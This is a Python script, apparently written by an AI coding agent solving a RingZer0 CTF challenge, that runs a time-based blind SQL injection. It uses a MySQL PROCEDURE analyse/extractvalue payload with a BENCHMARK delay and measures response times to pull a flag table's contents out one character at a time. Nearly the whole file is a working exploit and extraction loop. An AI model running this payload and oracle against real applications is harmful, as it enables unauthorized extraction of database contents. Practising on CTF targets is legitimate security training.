#!/usr/bin/env python3
import string
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
PREFIX = "1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF("
SUFFIX = ",BENCHMARK(7000000,SHA1(1)),1))))),1)"


class Oracle:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers["User-Agent"] = "codex-ctf-star-flag"
        self.threshold = 2.0

    def once(self, cond):
        url = BASE + quote(PREFIX + cond + SUFFIX, safe="")
        start = time.time()
        try:
            self.s.get(url, timeout=25)
            return time.time() - start
        except requests.RequestException as exc:
            print(f"[!] {exc}")
            time.sleep(1)
            return None

    def check(self, cond, attempts=3):
        times = []
        slows = 0
        for _ in range(attempts):
            t = self.once(cond)
            if t is None:
                continue
            times.append(round(t, 3))
            if t > self.threshold:
                slows += 1
        ok = slows >= 2
        print(f"[{'T' if ok else 'F'}] {cond} -> {times}")
        return ok


def extract(o, expr, max_len=96):
    alphabet = "FLAG-" + string.ascii_letters + string.digits + "{}_@$.:/,-"
    seen = set()
    alphabet = "".join(c for c in alphabet if not (c in seen or seen.add(c)))
    out = ""
    for pos in range(1, max_len + 1):
        if o.check(f"LENGTH(({expr}))<{pos}"):
            return out
        for ch in alphabet:
            if o.check(f"ASCII(SUBSTR(({expr}),{pos},1))={ord(ch)}"):
                out += ch
                print(f"[+] {pos}: {ch!r} => {out!r}", flush=True)
                break
        else:
            raise RuntimeError(f"miss at {pos}; {out!r}")
        if out.startswith("FLAG-") and len(out) >= 10 and out[-1] not in string.ascii_letters + string.digits + "-_":
            return out
    return out


def main():
    o = Oracle()
    print("sanity true", o.check("1=1"))
    print("sanity false", o.check("1=2"))
    exprs = [
        "SELECT * FROM flag LIMIT 0,1",
        "SELECT * FROM `flag` LIMIT 0,1",
        "SELECT GROUP_CONCAT(*) FROM flag",
    ]
    for expr in exprs:
        if o.check(f"LENGTH(({expr}))>0", attempts=4):
            print(f"[+] extracting expr: {expr}")
            val = extract(o, expr)
            print(f"[+] CANDIDATE={val}")
            return
    print("[-] no scalar star expression worked")


if __name__ == "__main__":
    main()
